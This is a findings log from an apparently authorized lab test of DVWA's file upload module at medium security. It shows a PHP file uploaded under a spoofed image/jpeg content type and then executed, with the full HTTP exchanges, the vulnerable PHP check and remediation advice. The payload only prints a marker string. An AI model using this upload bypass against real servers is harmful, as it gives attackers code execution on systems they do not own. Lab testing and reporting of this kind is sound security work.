# Findings Log — DVWA File Upload, Security: Medium

- Target: DVWA (XAMPP) at http://[REDACTED_INTERNAL_IP]/dvwa/
- Scope: owner-authorized lab engagement (owner's own environment)
- Module: File Upload
- Security level: medium
- Date: 2026-08-18
- Methodology: scope -> recon -> enumeration -> vuln-analysis -> exploitation -> evidence -> report
- Traffic routing: all HTTP via Burp proxy (host 127.0.0.1:8080, Kali [REDACTED_INTERNAL_IP]:8080)

---

## F-001 — Client-reported MIME trust allows PHP upload bypass
- Phase: exploitation
- Status: confirmed
- Severity: critical
- Target/endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/upload/
- Timestamp: 2026-08-18T13:09:03Z
- Description: MEDIUM checks only the client-reported content type and size. Uploading `filemed.php` while declaring `Content-Type: image/jpeg` was accepted, and direct access to the uploaded file executed the PHP.
- Evidence:
  - Command: POST multipart upload `/dvwa/vulnerabilities/upload/?proof=upload-medium-20260818` with filename `filemed.php` and part content type `image/jpeg`, then GET `/dvwa/hackable/uploads/filemed.php?proof=upload-medium-exec-20260818`
  - Output: upload succeeded; execution response body was `UPLOADMED20260818`
  - Screenshot: ![File upload medium execution](evidence/upload-medium-exec.png)
  - Request/Response:

HTTP Request
```http
POST /dvwa/vulnerabilities/upload/?proof=upload-medium-20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Cookie: PHPSESSID=1pdtdm7pm0m3fkhqb4clhv1ngc; security=medium
Content-Type: multipart/form-data; ...

uploaded: filemed.php
Content-Type: image/jpeg
<?php echo 'UPLOADMED20260818'; ?>
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
...
<pre>../../hackable/uploads/filemed.php succesfully uploaded!</pre>
```

Execution request
```http
GET /dvwa/hackable/uploads/filemed.php?proof=upload-medium-exec-20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
```

Execution response
```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

UPLOADMED20260818
```
- Why these exchanges prove the finding: the application trusted attacker-controlled MIME metadata instead of validating the uploaded content.
- Impact: Server-side code execution remains possible.
- Remediation: Validate actual file content server-side, reject executable extensions, and store uploads outside executable paths.
- Vulnerable code:

```php
$uploaded_type = $_FILES[ 'uploaded' ][ 'type' ];
...
if( ( $uploaded_type == "image/jpeg" || $uploaded_type == "image/png" ) &&
    ( $uploaded_size < 100000 ) ) {
```
- Why it is vulnerable: `$_FILES['type']` is client-controlled and cannot be trusted.
- File/path reference: `D:\xampp\htdocs\dvwa\vulnerabilities\upload\source\medium.php`
